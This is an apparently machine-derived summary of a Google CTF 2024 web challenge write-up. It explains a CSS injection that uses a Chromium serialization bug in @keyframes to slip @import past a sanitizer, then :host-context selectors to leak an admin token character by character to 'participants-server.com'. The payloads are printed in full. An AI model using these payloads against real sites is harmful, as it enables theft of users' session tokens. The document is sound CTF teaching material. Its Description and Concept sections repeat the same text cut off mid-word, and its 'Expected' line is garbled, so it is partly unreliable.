# Imported HTML

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F2F6483F480F27EF`
> Repository: google/google-ctf
> Original path: 2024/quals/web-in-the-shadows/README.md
> Source: https://github.com/google/google-ctf/blob/3aae686bc6fc976304c7d50b9c3b6b6ada3613a7/2024/quals/web-in-the-shadows/README.md
> License: Apache-2.0
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** 2024
**Difficulty:** 

## Description

In order to solve the challenge, the participants will have to solve the following problems: 1. The shadow DOM provides a natural encapsulation layer for CSS. The participants need to find that there exist only a handful of functions which allow breaking the encapsulation (although still in a limited way), such as: :host or :host-context. 1. The token is very long and cannot be realistically exfiltrated in a single stylesheet. Therefore it is required to use @import and use tricks to exfiltrate the whole token with a single injection point (tricks from my old blog post can be used here). 1. The CSS sanitizer parses the CSS and explicitly disallows @import. The only way to inject your own CSS is to abuse a bug in Chromium in CSS serialization in certain at-rules such as @keyframes. 1. @import is allowed in CSS only if it appears before other at-rules and qualified rules. Therefore, to mak

## Concept

In order to solve the challenge, the participants will have to solve the following problems: 1. The shadow DOM provides a natural encapsulation layer for CSS. The participants need to find that there exist only a handful of functions which allow breaking the encapsulation (although still in a limited way), such as: :host or :host-context. 1. The token is very long and cannot be realistically exfiltrated in a single stylesheet. Therefore it is required to use @import and use tricks to exfiltrate the whole token with a single injection point (tricks from my old blog post can be used here). 1. The CSS sanitizer parses the CSS and explicitly disallows @import. The only way to inject your own CSS is to abuse a bug in Chromium in CSS serialization in certain at-rules such as @keyframes. 1. @import is allowed in CSS only if it appears before other at-rules and qualified rules. Therefore, to mak

## Objective

Reproduce the documented solution for Imported HTML and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Token format
- The stylesheet
- The stylesheet (command 2)
- The imported stylesheet

## Tools

python

## Phases

### analysis: Token format

The expected format of the token is (in pseudo-Python’s notation): Thanks to HMAC, we won’t have to store valid tokens; we’ll be able to tell if the token is valid, and if the token belongs to an admin user. The first digit of will be “1” only if run by the XSS bot.

```python
first_part = ("1" if user_is_admin else "0") + random_hex(31)
timestamp = current_time + timedelta(minutes=5)
payload = first_part + timestamp
sig = hmacsha256(payload)
token = <REDACTED_SECRET> + sig
```

### analysis: The stylesheet

Because of a Chromium bug, after re-serialization, the stylesheet will have the following form: The initial @keyframes has two values which is incorrect per CSS spec and the declaration will be ignored by the parsed. Therefore @import becomes the first statement which is valid. The additional slash (in @\import) is to ensure that step e of the sanitizer, described above, won’t block the stylesheet.

Documented artifact:
@keyframes a\ b\;\@\\import\'https\:\/\/participants-server.com\'\; {
}

### analysis: The stylesheet (command 2)

Because of a Chromium bug, after re-serialization, the stylesheet will have the following form: The initial @keyframes has two values which is incorrect per CSS spec and the declaration will be ignored by the parsed. Therefore @import becomes the first statement which is valid. The additional slash (in @\import) is to ensure that step e of the sanitizer, described above, won’t block the stylesheet.

Documented artifact:
@keyframes a b;@\import'https://participants-server.com';{}

### analysis: The imported stylesheet

The core idea is to use :host-context to break the encapsulation of the shadow DOM and steal the token char-by-char. While not shown in this readme, tricks from CSS data exfiltration in Firefox via a single injection point can be used to exfiltrate the token in one go.

Documented artifact:
:host-context(body[secret^="a"]) {
 background: url("https://participants-server.com/a");
}
:host-context(body[secret^="b"]) {
 background: url("https://participants-server.com/b");
}
/* .... */

**Expected:** shown in this readme, tricks from CSS data exfiltration in Firefox via a single injection point can be used to exfiltrate the token in one go.

## Source

- Repository: `google/google-ctf`
- Path: `2024/quals/web-in-the-shadows/README.md`
- Commit: `3aae686bc6fc976304c7d50b9c3b6b6ada3613a7`
- URL: https://github.com/google/google-ctf/blob/3aae686bc6fc976304c7d50b9c3b6b6ada3613a7/2024/quals/web-in-the-shadows/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
